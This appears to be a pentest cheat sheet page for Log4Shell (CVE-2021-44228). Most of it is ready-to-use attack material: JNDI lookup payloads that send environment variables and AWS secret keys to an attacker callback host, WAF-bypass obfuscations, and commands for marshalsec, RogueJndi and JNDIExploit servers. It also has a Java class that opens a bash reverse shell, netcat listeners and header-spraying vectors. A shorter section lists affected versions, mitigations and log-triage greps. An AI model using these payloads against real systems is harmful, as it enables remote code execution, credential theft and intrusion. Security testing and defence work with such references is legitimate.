---
title: "Log4Shell Cheat Sheet: JNDI Payloads, Callbacks and Bypasses"
description: >-
  Log4Shell and JNDI testing references for lookup payloads, obfuscation, callback servers, injection points, version checks and mitigations.
icon: bug
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Log4Shell / JNDI

{% hint style="info" %}
**What is Log4Shell / JNDI?**

Log4Shell is a Log4j 2 vulnerability where logged input can trigger a JNDI lookup in affected configurations. A lookup callback confirms interpretation or network reachability; it is not by itself proof of remote code execution. Inspect the deployed dependency and its logging path, not just a package found on disk.
{% endhint %}

Use a unique callback identifier for each input. Network policy, DNS caching, asynchronous logging and patched lookup behavior affect the observations.

<details open>

<summary>Detection Payloads</summary>

{% code title="Inject into any logged field" overflow="wrap" %}
```text
${jndi:ldap://${hostName}.x.attacker.oast.fun/a}
```
{% endcode %}

{% code title="Blind detection" overflow="wrap" %}
```text
${jndi:dns://attacker.oast.fun/x}
```
{% endcode %}

{% code title="Baseline test" overflow="wrap" %}
```text
${jndi:ldap://attacker.oast.fun/a}
```
{% endcode %}

{% code title="HTTP headers" overflow="wrap" %}
```http
X-Api-Version: ${jndi:ldap://${hostName}.hdr.attacker.oast.fun/a}
```
{% endcode %}

{% code title="RMI fallback" overflow="wrap" %}
```text
${jndi:rmi://attacker.oast.fun:1099/a}
```
{% endcode %}

{% code title="Encrypted callback" overflow="wrap" %}
```text
${jndi:ldaps://attacker.oast.fun/a}
```
{% endcode %}

{% code title="Lookup-based exfiltration" overflow="wrap" %}
```text
username=${jndi:ldap://${env:USER}.${sys:java.version}.attacker.oast.fun/a}
```
{% endcode %}

{% code title="Cloud env exfiltration" overflow="wrap" %}
```text
${jndi:ldap://${env:AWS_SECRET_ACCESS_KEY}.attacker.oast.fun}
```
{% endcode %}

</details>

<details open>

<summary>WAF Bypass / Obfuscation</summary>

{% code title="Most common bypass" overflow="wrap" %}
```text
${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://attacker.oast.fun/a}
```
{% endcode %}

{% code title="Case-lookup obfuscation" overflow="wrap" %}
```text
${${lower:j}${lower:n}${lower:d}${lower:i}:${lower:l}${lower:d}a${lower:p}://attacker.oast.fun/a}
```
{% endcode %}

{% code title="env/sys/date default fallback" overflow="wrap" %}
```text
${${env:ENV_NAME:-j}ndi${env:ENV_NAME:-:}${env:ENV_NAME:-l}dap${env:ENV_NAME:-:}//attacker.oast.fun/a}
```
{% endcode %}

{% code title="date-pattern smuggling" overflow="wrap" %}
```text
${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:ldap://attacker.oast.fun/a}
```
{% endcode %}

{% code title="Protocol-only obfuscation" overflow="wrap" %}
```text
${jndi:${lower:l}${lower:d}${lower:a}${lower:p}://attacker.oast.fun/a}
```
{% endcode %}

{% code title="Authority confusion" overflow="wrap" %}
```text
${jndi:ldap://127.0.0.1#attacker.oast.fun/a}
```
{% endcode %}

{% code title="Encoding evasion" overflow="wrap" %}
```text
${jndi:ldap://attacker%2eoast%2efun/a}
```
{% endcode %}

{% code title="Arbitrary lookup name" overflow="wrap" %}
```text
${j${k8s:k5:-ndi}:ldap://attacker.oast.fun/a}
```
{% endcode %}

</details>

<details open>

<summary>Callback / Exploit Server Setup</summary>

{% code title="marshalsec LDAP server" overflow="wrap" %}
```bash
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://ATTACKER:8888/#Exploit" 1389
```
{% endcode %}

{% code title="marshalsec RMI server" overflow="wrap" %}
```bash
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.RMIRefServer "http://ATTACKER:8888/#Exploit" 1099
```
{% endcode %}

{% code title="Host the class" overflow="wrap" %}
```bash
javac Exploit.java -source 8 -target 8 ; python3 -m http.server 8888
```
{% endcode %}

{% code title="RCE gadget" overflow="wrap" %}
```java
public class Exploit { static { try { Runtime.getRuntime().exec(new String[]{"/bin/bash","-c","bash -i >& /dev/tcp/ATTACKER/4444 0>&1"}); } catch(Exception e){} } }
```
{% endcode %}

{% code title="One-shot toolkit" overflow="wrap" %}
```bash
java -jar JNDIExploit-1.4-SNAPSHOT.jar -i ATTACKER -p 8080
```
{% endcode %}

{% code title="Post-mitigation gadgets" overflow="wrap" %}
```bash
java -jar rogue-jndi/target/RogueJndi-1.1.jar --command "bash -c {echo,YmFzaCAtaQ==}|{base64,-d}|{bash,-i}" --hostname ATTACKER
```
{% endcode %}

{% code title="Reverse-shell catcher" overflow="wrap" %}
```bash
nc -lvnp 4444
```
{% endcode %}

{% code title="OOB confirmation" overflow="wrap" %}
```text
interactsh-client -v   # or use a Collaborator / webhook.site URL as the JNDI host
```
{% endcode %}

</details>

<details open>

<summary>Injection Points / Spray Vectors</summary>

{% code title="Per-subdomain tagging lets you fingerprint the firing field" overflow="wrap" %}
```text
User-Agent: ${jndi:ldap://ua.attacker.oast.fun/a}
```
{% endcode %}

{% code title="Proxy/LB layer" overflow="wrap" %}
```http
X-Forwarded-For: ${jndi:ldap://xff.attacker.oast.fun/a}
```
{% endcode %}

{% code title="Auth header" overflow="wrap" %}
```http
Authorization: Basic ${jndi:ldap://authz.attacker.oast.fun/a}
```
{% endcode %}

{% code title="Form body" overflow="wrap" %}
```text
POST /login  username=${jndi:ldap://login.attacker.oast.fun/a}&password=x
```
{% endcode %}

{% code title="URL parameter" overflow="wrap" %}
```text
GET /?q=${jndi:ldap://param.attacker.oast.fun/a}
```
{% endcode %}

{% code title="Non-HTTP protocols" overflow="wrap" %}
```text
Subject: ${jndi:ldap://smtp.attacker.oast.fun/a}
```
{% endcode %}

{% code title="TLS layer" overflow="wrap" %}
```text
TLS SNI / client-cert CN: ${jndi:ldap://sni.attacker.oast.fun/a}
```
{% endcode %}

{% code title="Carpet-bomb the request" overflow="wrap" %}
```text
X-Druid-Comment / hidden API fields: ${jndi:ldap://api.attacker.oast.fun/a}
```
{% endcode %}

</details>

<details open>

<summary>Affected Versions &amp; Mitigations</summary>

{% code title="Critical / RCE" overflow="wrap" %}
```text
CVE-2021-44228 — Log4j 2.0-beta9 through 2.14.1 (the original Log4Shell, CVSS 10.0)
```
{% endcode %}

{% code title="Patch bypass" overflow="wrap" %}
```text
CVE-2021-45046 — 2.15.0 incomplete fix
```
{% endcode %}

{% code title="DoS" overflow="wrap" %}
```text
CVE-2021-45105 — 2.0-alpha1 through 2.16.0
```
{% endcode %}

{% code title="Config-dependent RCE" overflow="wrap" %}
```text
CVE-2021-44832 — through 2.17.0
```
{% endcode %}

{% code title="Fixed versions" overflow="wrap" %}
```text
Patched lines: 2.3.2 (Java 6), 2.12.4 (Java 7), 2.17.1 (Java 8+)
```
{% endcode %}

{% code title="Scope clarification" overflow="wrap" %}
```text
Not vulnerable to JNDI RCE: Log4j 1.x (EOL, but check CVE-2021-4104 JMSAppender), Logback, java.util.logging
```
{% endcode %}

{% code title="Mitigation flag" overflow="wrap" %}
```text
-Dlog4j2.formatMsgNoLookups=true  /  LOG4J_FORMAT_MSG_NO_LOOKUPS=true
```
{% endcode %}

{% code title="JVM hardening" overflow="wrap" %}
```text
-Dcom.sun.jndi.ldap.object.trustURLCodebase=false (default since 8u191/11.0.1)
```
{% endcode %}

</details>

<details open>

<summary>Post-Exploitation &amp; Verification</summary>

{% code title="Quick command exec" overflow="wrap" %}
```text
${jndi:ldap://ATTACKER/Basic/Command/Base64/aWQ=}   (JNDIExploit path)
```
{% endcode %}

{% code title="Reverse shell" overflow="wrap" %}
```text
${jndi:ldap://ATTACKER/Basic/ReverseShell/ATTACKER/4444}
```
{% endcode %}

{% code title="Modern bypass gadget" overflow="wrap" %}
```text
${jndi:ldap://ATTACKER/TomcatBypass/Command/Base64/...} or /GroovyBypass/...
```
{% endcode %}

{% code title="Version forensics on host" overflow="wrap" %}
```bash
find / -name 'log4j-core-*.jar' 2>/dev/null ; unzip -p log4j-core-*.jar META-INF/MANIFEST.MF | grep -i version
```
{% endcode %}

{% code title="Log triage / IR" overflow="wrap" %}
```bash
grep -rIE '\$\{jndi:(ldap|ldaps|rmi|dns|iiop|corba|nis|nds)' /var/log
```
{% endcode %}

{% code title="Dependency hunting" overflow="wrap" %}
```bash
grep -lr log4j ~/.m2 ; jdeps --list-deps app.jar ; mvn dependency:tree | grep log4j
```
{% endcode %}

{% code title="Self-patching artifact" overflow="wrap" %}
```text
logout4shell / log4j-vaccine: inject ${jndi:ldap://.../vaccine} to set formatMsgNoLookups in-place
```
{% endcode %}

{% code title="Egress mapping" overflow="wrap" %}
```text
Egress test: ${jndi:dns://INTERNAL-DNS/...} vs ${jndi:ldap://EXTERNAL/...}
```
{% endcode %}

</details>
